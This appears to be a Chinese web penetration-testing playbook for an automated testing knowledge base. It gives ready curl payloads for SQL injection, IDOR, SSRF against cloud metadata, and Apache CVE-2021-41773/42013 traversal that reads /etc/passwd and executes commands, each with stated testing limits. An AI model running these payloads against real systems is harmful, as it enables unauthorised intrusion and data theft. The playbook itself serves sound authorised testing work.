# Web 安全测试参考手册 (Web Inspection Playbooks)

> 整理自实战演练与 Strix 安全知识库，采用 ExpeL 规则状态机（置信度与自动淘汰机制）持续维护。

---

## SQL 注入 (SQL Injection) <a id="sqli-testing"></a>
`[ExpeL Confidence: 3 | Hits: 2]`

### 攻击面与指纹
- 接口包含动态查询或拼接参数（GET `?id=`, `?category=`, POST JSON/Form）；
- 响应报错包含：`SQL syntax`, `mysql_fetch`, `pg_query`, `ORA-`, `Unclosed quotation mark`。

### 探测与测试
- 报错注入：触发类型转换或语法错误获取版本信息；
- 布尔盲注：比对 `AND 1=1` 与 `AND 1=2` 的响应差异；
- 延时注入：使用 `SLEEP(5)` 或 `pg_sleep(5)` 测定响应延迟。

```bash
# 报错与类型探测原型
curl -s "http://<TARGET_HOST>:<PORT>/api/items?id=1'" -H "Accept: application/json"

# MySQL 报错提取版本原型
curl -s "http://<TARGET_HOST>:<PORT>/api/items?id=1%20AND%20extractvalue(1,concat(0x7e,version()))"
```

### 验证判据
- 响应包含明确的数据库语法报错信息，或成功提取出数据库版本号。

### 注意事项与限制
- 仅允许使用只读查询（`SELECT`），严禁执行 `DROP`、`UPDATE`、`DELETE` 或任何破坏性操作。

---

## 对象级越权访问 (IDOR / BOLA) <a id="idor-bola"></a>
`[ExpeL Confidence: 3 | Hits: 2]`

### 攻击面与指纹
- RESTful 接口包含资源标识符（`/api/<RESOURCE>/<ID>` 或 `?user_id=<ID>`）；
- 标识符为连续数字、自增 ID 或可枚举哈希。

### 探测与测试
1. 记录正常请求的报文结构；
2. 移除 `Authorization`、`Cookie` 凭据重新发包；
3. 替换为其他用户的资源 ID 发包。

```bash
# 移除认证凭据直接访问私有资源
curl -s -i "http://<TARGET_HOST>:<PORT>/api/orders/<ID>" -H "Accept: application/json"
```

### 验证判据
- 状态码返回 `HTTP 200 OK`，且响应体包含属于其他主体的私有业务数据（如 `order_id`, `email`, `user_id`）。

### 注意事项与限制
- 仅抽样 1~2 个样本证明越权存在即止，严禁大范围连续遍历。

---

## 服务端请求伪造 (SSRF) <a id="ssrf-testing"></a>
`[ExpeL Confidence: 2 | Hits: 1]`

### 攻击面与指纹
- 接口接收外部 URL、图片地址或 Webhook（如 `url=`, `webhook=`, `target=`）。

### 探测与测试
- 回环地址测试：`http://127.0.0.1:80`, `http://localhost`, `http://[::1]`；
- 内网元数据探测：`http://169.254.169.254/latest/meta-data/`。

```bash
# 探测回环接口
curl -s -X POST "http://<TARGET_HOST>:<PORT>/api/fetch" \
  -H "Content-Type: application/json" \
  -d '{"url": "http://127.0.0.1:80/admin"}'
```

### 验证判据
- 响应包含本地管理界面回显或仅在内部监听的服务数据。

### 注意事项与限制
- 证明存在后立即停止，不得用于扫描内部未授权网络。

---

## Apache 路径穿越与代码执行 (CVE-2021-41773/42013) <a id="apache-traversal"></a>
`[ExpeL Confidence: 3 | Hits: 2]`

### 攻击面与指纹
- HTTP 响应头含 `Server: Apache/2.4.49` 或 `Apache/2.4.50`；
- 配置了 Alias 别名目录（如 `/icons/` 或 `/cgi-bin/`）。

### 探测与测试
- Apache 2.4.49: 使用单重编码 `.%2e` 或 `%2e%2e` 绕过路径归一化；
- Apache 2.4.50: 使用双重编码 `%%32%65%%32%65` 或 `%252e%252e`。

```bash
# 文件读取探测（必须带 --path-as-is）
curl -s --path-as-is "http://<TARGET_HOST>:<PORT>/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"

# 命令执行探测 (POST cgi-bin)
curl -s --path-as-is -d "echo Content-Type: text/plain; echo; id" \
  "http://<TARGET_HOST>:<PORT>/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/bin/sh"
```

### 验证判据
- 文件读取：响应匹配 `root:.*:0:0:`；
- 命令执行：响应匹配 `uid=\d+\([^)]+\)\s+gid=\d+\([^)]+\)`。

### 注意事项与限制
- curl 必须显式携带 `--path-as-is`，否则客户端本地会先行规范化路径；
- 仅允许执行只读命令（如 `id`, `whoami`）。

---

## 响应头与多层编码隐写分析 <a id="header-discovery"></a>
`[ExpeL Confidence: 2 | Hits: 1]`

### 攻击面与指纹
- 响应头含自定义 Cookie（如 `Set-Cookie: URI=%2Fv%2F...`）或 `X-` 调试头；
- HTML 源码中包含注释（`<!-- ... -->`）或样式隐藏（`display:none`）。

### 探测与测试
```bash
# 提取响应头 Cookie 与隐蔽路径
curl -s -I "http://<TARGET_HOST>:<PORT>/" | grep -iE 'set-cookie|x-'

# 多层解码管道 (Hex -> Base64 -> Plain)
echo -n "<ENCODED_HEX>" | xxd -r -p | base64 -d
```

### 验证判据
- 提取出可访问的有效子路径（如 `/v/<HASH>/`）或语义明文。
